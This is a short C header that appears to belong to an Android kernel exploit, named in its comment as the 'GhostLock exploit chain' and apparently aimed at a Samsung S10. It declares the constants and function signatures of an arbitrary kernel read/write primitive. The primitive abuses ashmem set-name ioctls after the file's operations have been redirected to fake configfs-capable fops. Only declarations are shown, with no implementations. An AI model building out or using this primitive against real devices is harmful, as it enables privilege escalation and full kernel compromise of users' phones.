#ifndef S10_CFG_RW_H
#define S10_CFG_RW_H
#include <stdint.h>
#include <sys/types.h>

/*
 * Closed-binary-compatible ashmem/configfs rw primitive encoding.
 * Safe to call for offline encoding checks; actual kernel read/write only
 * makes sense after ashmem file->f_op has been redirected to the fake
 * configfs-capable fops installed by the GhostLock exploit chain.
 */

#define ASHMEM_MAGIC_DEVASHM UINT64_C(0x6d6873612f766564) /* "dev/ashm" */
#define ASHMEM_SET_NAME_IOCTL 0x41007701u
#define CFG_BLOB_LEN 128
#define CFG_NAME_LEN 256

void s10_cfg_build_blob(uint8_t blob[CFG_BLOB_LEN], uint64_t target, uint32_t len);
void s10_cfg_encode_name(uint8_t name[CFG_NAME_LEN], const uint8_t blob[CFG_BLOB_LEN]);
int  s10_cfg_install_name(int fd, uint64_t target, uint32_t len);
ssize_t s10_cfg_write_once(int fd, uint64_t target, const void *data, uint32_t len);
ssize_t s10_cfg_read_once(int fd, uint64_t target, void *data, uint32_t len);
int s10_cfg_probe_encode(uint64_t target, uint32_t len);

#endif
